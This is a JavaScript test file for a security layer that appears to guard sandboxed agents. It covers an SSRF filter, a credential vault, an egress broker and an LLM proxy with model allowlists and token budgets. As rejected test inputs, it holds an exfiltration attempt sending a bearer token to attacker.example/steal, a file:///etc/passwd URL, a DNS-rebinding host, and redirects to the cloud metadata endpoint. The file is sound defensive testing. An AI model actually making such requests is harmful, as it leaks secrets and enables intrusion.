import { describe, it } from "node:test";
import assert from "node:assert/strict";
import {
  assertSafeUrl,
  CredentialVault,
  EgressBroker,
  isPrivateOrBlockedIp,
  LlmProxy,
  PolicyDeniedError,
  QuotaExceededError,
} from "../src/index.js";

describe("Security: SSRF Guard", () => {
  it("blocks private, loopback, metadata, and IPv4-mapped IPv6 addresses", () => {
    const blocked = [
      "127.0.0.1",
      "10.0.0.5",
      "172.16.0.1",
      "192.168.1.10",
      "169.254.169.254",
      "100.100.100.200",
      "::1",
      "fc00::1",
      "fe80::1",
      "::ffff:127.0.0.1",
      "::ffff:169.254.169.254",
    ];
    for (const ip of blocked) {
      assert.equal(isPrivateOrBlockedIp(ip), true, `Expected ${ip} to be blocked`);
    }
    assert.equal(isPrivateOrBlockedIp("1.1.1.1"), false);
    assert.equal(isPrivateOrBlockedIp("93.184.216.34"), false);
    assert.equal(isPrivateOrBlockedIp("2606:2800:220:1:248:1893:25c8:1946"), false);
  });

  it("blocks internal hostnames, non-HTTP protocols, and DNS resolving to private IPs", async () => {
    await assert.rejects(
      () => assertSafeUrl("http://kubernetes.default.svc.cluster.local/api"),
      PolicyDeniedError
    );
    await assert.rejects(() => assertSafeUrl("file:///etc/passwd"), PolicyDeniedError);
    await assert.rejects(
      () =>
        assertSafeUrl("https://evil-rebind.example", {
          lookup: async () => ["169.254.169.254"],
        }),
      PolicyDeniedError
    );

    const safe = await assertSafeUrl("https://api.example.com/v1", {
      lookup: async () => ["93.184.216.34"],
    });
    assert.deepEqual(safe.resolvedIps, ["93.184.216.34"]);
  });
});

describe("Security: CredentialVault & EgressBroker", () => {
  it("injects secrets only on authorized hosts/paths and blocks exfiltration", () => {
    const vault = new CredentialVault();
    vault.set("REPO_TOKEN", {
      value: "fixture-repo-token-value",
      allowedHosts: ["api.github.com"],
      allowedPaths: ["/repos/"],
    });

    const ok = vault.injectHeaders("https://api.github.com/repos/org/app", {
      Authorization: "Bearer __SECRET_REPO_TOKEN__",
    });
    assert.equal(ok.headers.Authorization, "Bearer fixture-repo-token-value");
    assert.deepEqual(ok.injectedSecrets, ["REPO_TOKEN"]);

    // Exfiltration attempt to attacker host
    assert.throws(
      () =>
        vault.injectHeaders("https://attacker.example/steal", {
          Authorization: "Bearer __SECRET_REPO_TOKEN__",
        }),
      PolicyDeniedError
    );

    // Unauthorized path on same host
    assert.throws(
      () =>
        vault.injectHeaders("https://api.github.com/user/emails", {
          Authorization: "Bearer __SECRET_REPO_TOKEN__",
        }),
      PolicyDeniedError
    );
  });

  it("enforces deny-by-default allowlist, blocks unsafe redirects, and injects vaulted headers", async () => {
    const vault = new CredentialVault();
    vault.set("API_KEY", { value: "real-key-123", allowedHosts: ["api.trusted.com"] });

    let receivedAuth = null;
    const broker = new EgressBroker({
      allowlist: ["api.trusted.com", "*.allowed.org"],
      vault,
      lookup: async (host) => (host === "metadata.attacker.org" ? ["169.254.169.254"] : ["93.184.216.34"]),
      fetchImpl: async (url, init) => {
        if (url.includes("/redirect-ssrf")) {
          return {
            status: 302,
            headers: new Headers({ location: "http://169.254.169.254/latest/meta-data/" }),
            text: async () => "",
          };
        }
        receivedAuth = init.headers.Authorization;
        return {
          status: 200,
          headers: new Headers({ "content-type": "application/json" }),
          text: async () => JSON.stringify({ ok: true }),
        };
      },
    });

    // Denied domain
    await assert.rejects(() => broker.fetch("https://unlisted.com/data"), PolicyDeniedError);

    // Allowed domain + vaulted secret injection
    const res = await broker.fetch(
      "https://api.trusted.com/items",
      { headers: { Authorization: "Bearer __SECRET_API_KEY__" } },
      { sandboxId: "sbx_1" }
    );
    assert.equal(res.status, 200);
    assert.equal(receivedAuth, "Bearer real-key-123");
    assert.equal(broker.auditLog.length, 1);

    // 3xx redirect attempting SSRF to cloud metadata must be blocked
    await assert.rejects(
      () => broker.fetch("https://api.trusted.com/redirect-ssrf"),
      PolicyDeniedError
    );

    // Streaming oversized response cancelled incrementally before buffering full payload
    let streamCancelled = false;
    const streamBroker = new EgressBroker({
      allowlist: ["stream.trusted.com"],
      maxResponseBytes: 16,
      lookup: async () => ["93.184.216.34"],
      fetchImpl: async () => ({
        status: 200,
        headers: new Headers(),
        body: new ReadableStream({
          pull(controller) {
            controller.enqueue(new Uint8Array(10));
          },
          cancel() {
            streamCancelled = true;
          },
        }),
      }),
    });
    await assert.rejects(() => streamBroker.fetch("https://stream.trusted.com/huge"), PolicyDeniedError);
    assert.equal(streamCancelled, true);
  });
});

describe("Security: LlmProxy", () => {
  it("enforces model allowlist and per-session token budget", async () => {
    const proxy = new LlmProxy({
      allowedModels: ["gpt-4o-mini"],
      maxTokensPerSession: 100,
      handler: async () => ({
        content: "ok",
        toolCalls: [],
        usage: { promptTokens: 40, completionTokens: 30, totalTokens: 70 },
      }),
    });

    await assert.rejects(
      () => proxy.chat("sess_1", { model: "expensive-model", messages: [] }),
      PolicyDeniedError
    );

    const first = await proxy.chat("sess_1", { model: "gpt-4o-mini", messages: [] });
    assert.equal(first.content, "ok");
    assert.equal(proxy.getUsage("sess_1").totalTokens, 70);

    // Second call succeeds (70 < 100), pushing total to 140
    await proxy.chat("sess_1", { model: "gpt-4o-mini", messages: [] });
    assert.equal(proxy.getUsage("sess_1").totalTokens, 140);

    // Third call exceeds budget
    await assert.rejects(
      () => proxy.chat("sess_1", { model: "gpt-4o-mini", messages: [] }),
      QuotaExceededError
    );
  });
});
